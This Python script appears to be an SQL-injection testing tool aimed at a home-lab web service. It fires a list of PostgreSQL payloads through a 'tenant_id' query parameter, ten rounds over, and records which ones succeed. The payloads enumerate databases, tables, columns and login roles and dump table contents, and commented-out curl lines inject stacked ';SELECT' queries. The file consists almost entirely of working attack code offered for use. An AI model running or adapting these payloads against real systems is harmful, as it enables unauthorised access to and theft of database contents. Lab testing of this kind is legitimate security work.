#!/usr/bin env python3
import os
import time
import requests
from pprint import pprint


print(os.ctermid())
payloads = [
        # Core Versioning
        "select version()", # List database version string
        "select current_setting('server_version')", 

        # Database info
        "select datname from pg_database",
        "select current_database(), pg_size_pretty(pg_database_size(current_database()))",
        "select datname from pg_database where not datistemplate", # Get all database on server

        # Table enumeration
        "select tablename from pg_tables where schemaname='public'", # Dump all tables listed as public
        "select table_schema, table_name from information_schema.tables",

        # Data Dump dummy_table
        "select * from dummy_table", # List all columns in dummy_table
        "select count(*) from dummy_table", # List count of rows in dummy_table
       
        # Data Dump documents
        "select * from documents",
        "select column_name, data_type from information_schema.columns where table_name='documents'", # List all column names with their data type from documents

        # Dump users and connection info
        "select rolname from pg_roles where rolcanlogin=true", # List users that can login
        "select rolname from pg_roles where rolcanlogin=true", # List PostgreSQL Users
        "select count(*) as connections from pg_stat_activity", # Active DB connections
        "select setting as current_setting from pg_settings where name = 'max_connections'", # List max allowed connections

        # System stats
        "select count(*) from pg_stat_activity",
        "select extname, extversion from pg_extension",
        ]

result_ctr = 0
results_success = {}
results_fail = {}

for i in range(10):
    for payload in payloads:
        query_dict = {'tenant_id': payload }
        r = requests.get("http://compute.home.lab:5000/documents", params=query_dict)
        if r.status_code == 200:
            results_success[result_ctr] = [ r.status_code, payload ]
            print (r.status_code)
        elif r.status_code != 200:
            results_fail[result_ctr] = [r.status_code, payload ]
            print (r.status_code)
        result_ctr += 1

pprint(results_success, sort_dicts=False)

print("Requests Sent: {}".format(result_ctr))
print("Requests that returned 200: {}".format(len(results_success)))
print("Requests that return not 200: {}".format(len(results_fail)))


#for i in range(1):
#    for payload in payloads:
#        print("Request {}".format(payload))
#        inject = "curl -G --data-urlencode \"tenant_id={}\" http://compute.home.lab:5000/documents".format(payload)
#        os.system(inject)
#        time.sleep(.5)


# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20version();"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20COUNT(*)%20FROM%20dummy_table;"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20name,%20age%20FROM%20dummy_table;"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20tablename%20FROM%20pg_tables%20WHERE%20schemaname='public';"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20column_name,%20data_type%20FROM%20information_schema.columns%20WHERE%20table_name='documents';"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20datname,%20pg_database_size(datname)%20FROM%20pg_database;"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20rolname%20FROM%20pg_roles%20WHERE%20rolcanlogin=true;"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20count(*)%20as%20active_connections%20FROM%20pg_stat_activity%20WHERE%20datname='docs';"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20datname,%20pg_size_pretty(pg_database_size(datname))%20as%20size%20FROM%20pg_database;"
